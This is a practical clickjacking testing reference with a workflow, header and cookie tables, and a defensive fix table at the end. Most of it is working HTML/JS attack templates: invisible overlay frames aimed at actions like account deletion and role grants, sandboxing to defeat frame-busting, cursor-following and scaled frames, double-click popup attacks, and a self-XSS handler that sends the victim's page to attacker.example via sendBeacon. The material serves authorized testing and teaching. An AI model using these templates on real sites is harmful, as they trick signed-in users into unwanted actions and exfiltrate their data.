---
title: Clickjacking — Reference
brand: Click<span>jacking</span>
tagline: Clickjacking reference · somebody else's hand on your button
sub: The page is real, the session is real, the token is real. Only the person pressing does not know what they press
---
A practical reference for testing **clickjacking** (UI redressing): getting a signed-in person
to press a button of the target site without knowing it. Use only on systems you are
authorized to test.

# Workflow

```
1. Pick the action: one press that is worth something (grant, approve, delete, share, allow).
2. Can the page of that button be framed? Read the headers of that page, not of the home page.
3. Inside a frame of another site, does it come out signed in? That depends on the cookie.
4. Line it up: where is the middle of the button? Decoy under it, frame over it, opacity 0.
5. More than a press? Fill fields from the address, add a decoy for each step.
6. Refused or signed out in a frame? Another route, a page of the same site, or no frame at all.
7. Deliver it: the victim has to be signed in and has to press.
```

A token against CSRF does not help here. The form is sent by the real page, from the real
session, with the real token: the only thing missing is the person's intention.

# Can it be framed? {#headers}

```
# the headers of the page that has the button, with a session
curl -s -o /dev/null -D - -b 'session=...' https://target.example/account/delete | grep -iE '^(x-frame-options|content-security-policy)'
```

| The answer carries | Can another site frame it? |
|---|---|
| Nothing | **Yes** |
| `X-Frame-Options: DENY` | No |
| `X-Frame-Options: SAMEORIGIN` | Only pages of the same origin |
| `X-Frame-Options: ALLOW-FROM https://…`, `ALLOWALL` or any other value | **Yes**: browsers dropped ALLOW-FROM and ignore what they do not understand |
| `Content-Security-Policy: frame-ancestors 'none'` | No |
| `frame-ancestors 'self'` | Only the same origin |
| `frame-ancestors https://*.example.com` | From any of those hosts: one XSS or one upload on a subdomain is enough |
| Both headers, and they disagree | `frame-ancestors` wins where it is supported: `DENY` with `frame-ancestors *` is framable |
| Either of them in a `<meta>` tag, or `Content-Security-Policy-Report-Only` | **Yes**: neither is enforced |
| `default-src`, `frame-src`, `Cross-Origin-Opener-Policy`, `Cross-Origin-Resource-Policy` | **Yes**: none of them is about who frames the page |

Headers are set route by route. Check every way of reaching the same form: the mobile site,
the print view, an old path, an API-style page, the page after a redirect, error pages.

```
<!-- the quickest test: save, open while signed in -->
<iframe src="https://target.example/account/delete" width="900" height="600"></iframe>
```

# Does it come out signed in?

A frame of another site is a cross-site request. Whether the session travels depends on the
cookie.

| The framing page is on | `SameSite=None; Secure` | no SameSite, `Lax` or `Strict` |
|---|---|---|
| Another site | Sent in Chromium. Firefox and Safari keep third-party cookies apart | Not sent: the frame shows the sign-in page |
| The same site: another subdomain, another port | Sent | Sent |

So a `Lax` cookie stops a frame from elsewhere, and does nothing against a page of the same
site that the attacker controls: an upload, user HTML, a forgotten subdomain, an XSS.

# One click {#overlay}

```
<!doctype html>
<style>
  body   { margin: 0 }
  iframe { position: absolute; left: 0; top: 0; width: 900px; height: 600px; border: 0; opacity: 0; z-index: 2 }
  button { position: absolute; left: 317px; top: 282px; transform: translate(-50%, -50%); z-index: 1 }
</style>
<button>Click me</button>
<iframe src="https://target.example/keys/lend?to=me" scrolling="no"></iframe>
```

The decoy is below and the frame above: the press goes to the frame. While lining it up, use
`opacity: .4`; to deliver it, `0`. The two numbers are the middle of the real button inside
its page.

```
// in the console of the target page: the middle of every button
[...document.querySelectorAll('button, input[type=submit], a')].map(b => { const r = b.getBoundingClientRect();
  return [b.innerText || b.value, Math.round(r.left + r.width / 2), Math.round(r.top + r.height / 2)] })
```

The page inside the frame is laid out for the width of the frame, not of the window: measure
with a window as wide as the frame, or measure inside the frame itself.

| Variant | How |
|---|---|
| The decoy on top | Cover the frame with your own layer and give it `pointer-events: none`: the press passes through, and the frame can stay opaque |
| Only the button shows | A small box with `overflow: hidden` and the frame shifted inside it: the victim sees the real button and nothing around it |
| Burp | *Burp Clickbandit* records the clicks on the real page and writes the HTML |

# Fields that have to be filled {#prefill}

A press is all the victim gives. Whatever has to be typed must already be there.

| Where the value comes from | Try |
|---|---|
| The address | `?email=me@example.org`, the name of the field, its `id`, names seen in the page's script, `#email=…` |
| What was saved last | Set it first by another road: a draft, an invitation, a profile field |
| Nowhere | Drag and drop of text into the frame (Firefox only), or another action |

```
<iframe src="https://target.example/profile/email?email=me@example.org"></iframe>
```

# More than one click {#steps}

Confirmations move the second button on purpose, often putting Cancel where the first one
was. One decoy for each step, pressed in order.

```
<button style="left:302px;top:282px">Click me first</button>
<button style="left:638px;top:362px">Click me next</button>
<iframe src="https://target.example/claims/approve?id=7" scrolling="no"></iframe>
```

```
<!-- one decoy that moves: the page loses focus when the frame is pressed -->
<script>
onblur = () => setTimeout(() => { decoy.style.left = '638px'; decoy.style.top = '362px'; decoy.textContent = 'Click again' }, 700)
</script>
```

Measure the second position with the confirmation open.

# When the page defends itself with a script {#buster}

| What the page does when framed | The frame |
|---|---|
| Leaves: `top.location = self.location` | `sandbox="allow-forms allow-same-origin"`: no scripts, so it never runs |
| Empties itself, or hides its content | The same |
| Leaves, and the button needs JavaScript | `sandbox="allow-forms allow-scripts allow-same-origin"`: scripts run, moving the top window is not allowed |
| Is hidden by CSS and only shown by a script when it is on top | Nothing to do with a frame: see the double click |

```
<iframe sandbox="allow-forms allow-same-origin" src="https://target.example/roles?member=me"></iframe>
```

Keep `allow-same-origin`: without it the page runs as a nameless origin, and its cookies and
its token checks may not survive. Browsers already stop a frame of another site from moving
the top window without a click of its own.

# When nobody knows where the click will land {#aim}

```
<!-- the button, thirty times as large, centred on the window -->
<style>
  html, body { margin: 0; height: 100%; overflow: hidden }
  iframe { position: fixed; left: 0; top: 0; width: 900px; height: 600px; border: 0; opacity: 0; transform-origin: 0 0;
           transform: translate(calc(50vw - 30 * 302px), calc(50vh - 30 * 282px)) scale(30) }
</style>
<h1>Tap anywhere to continue</h1>
<iframe src="https://target.example/bookings/approve?id=7" scrolling="no"></iframe>
```

```
<!-- the button follows the mouse: only a small circle of the frame is alive -->
<style>
  iframe { position: absolute; width: 900px; height: 600px; border: 0; opacity: 0; clip-path: circle(14px at 302px 282px) }
</style>
<iframe id="f" src="https://target.example/bookings/approve?id=7"></iframe>
<script>onmousemove = e => { f.style.left = e.pageX - 302 + 'px'; f.style.top = e.pageY - 282 + 'px' }</script>
```

Chromium discards a click on a frame of another site that has just moved, so the following
frame needs the mouse to rest for a moment. The scaled frame does not move.

# Framed from the same site {#same-site}

`SAMEORIGIN`, `frame-ancestors 'self'` and a `Lax` or `Strict` cookie all ask one question:
is the page around the frame ours? A page of the same origin that the attacker writes answers
yes to all three.

| Where such a page comes from | Notes |
|---|---|
| A feature that shows the user's HTML (notices, profiles, templates, help pages) | Scripts are usually off. A frame, a button and a style sheet are not scripts |
| A file upload served from the same origin: `.html`, `.svg` | |
| An HTML injection too limited for XSS | Often enough for a frame and a decoy |
| Any XSS on the origin | Then the click is not needed |

```
<style>
  .f { position: fixed; left: 0; top: 0; width: 900px; height: 600px; border: 0; opacity: 0; z-index: 20 }
  .b { position: fixed; left: 292px; top: 282px; transform: translate(-50%, -50%); z-index: 10 }
</style>
<button class="b">Click me</button>
<iframe class="f" src="/office/observers?add=me"></iframe>
```

The victim has to land on that page: a link is enough, or a page of yours that sends them on.

# A click that ends in script {#script}

A self-XSS, one that only fires when the victim fills a form and presses its button, is not
worth much alone. Framed, with the form filled from the address, the press is the victim's.

```
<iframe src="https://box.example/?name=%3Cimg%20src%3Dx%20onerror%3D...%3E&message=hi"></iframe>
```

```
// what the handler can do: it runs as the framed site, with the victim's session
fetch('/mine').then(r => r.text()).then(t => navigator.sendBeacon('https://attacker.example/c', t))
```

No sandbox this time: the script has to run. Encode the payload for the address (`+` as
`%2b`, `&` as `%26`).

# No frame: the double click {#double}

When the page cannot be framed at all, it can still be opened in a window of its own, and a
top-level visit carries `Lax` cookies. The victim double-clicks on a small window of the
attacker's that lies over the real button. The first press closes that window; the second
lands on the page underneath.

```
<!-- page one. X, Y: the middle of the real button in its page -->
<button onclick="go()">Click to open it</button>
<script>
const X = 300, Y = 282;
function go() {
  const bars = outerHeight - innerHeight;              // what this window has above its page
  open('two.html', 'w', 'width=300,height=200,left=' + (screenX + X - 150) + ',top=' + (screenY + bars + Y - 100 - 60));
  location = 'https://target.example/office/delegate?to=me';
}
</script>
```

```
<!-- two.html: one big button. mousedown, not click: the window has to go before the second press -->
<style>body { margin: 0 } button { width: 100%; height: 100vh }</style>
<button onmousedown="window.close()">Click twice to confirm</button>
```

The 60 is the title and address bar of the pop-up itself. `X-Frame-Options`,
`frame-ancestors` and `SameSite=Lax` do not see any of this. `SameSite=Strict` does stop it:
the page opens signed out.

# Reporting and fixing

| Finding | Fix |
|---|---|
| The page can be framed | `Content-Security-Policy: frame-ancestors 'none'` (or `'self'`), plus `X-Frame-Options: DENY` for old browsers, on every response |
| A header on some routes only | Set it in one place for the whole application, not page by page |
| `ALLOW-FROM`, a `<meta>` tag, Report-Only | Replace with `frame-ancestors` in a real header |
| A frame-busting script | Not a defence: a sandboxed frame switches it off |
| `SameSite=None` on the session | `Lax` or `Strict` unless the site really is embedded elsewhere |
| User HTML on the same origin | Serve it from another origin, or forbid frames in it with `frame-src 'none'` |
| A dangerous action in one press | Ask for the password or a typed word. A second button is one more decoy |
| Double click | Keep the button disabled until the pointer has moved or a moment has passed on the page |

In a report, name the action, show the headers of its page and attach the HTML: a frame at
`opacity: .4` over the decoy makes the point in one screenshot.
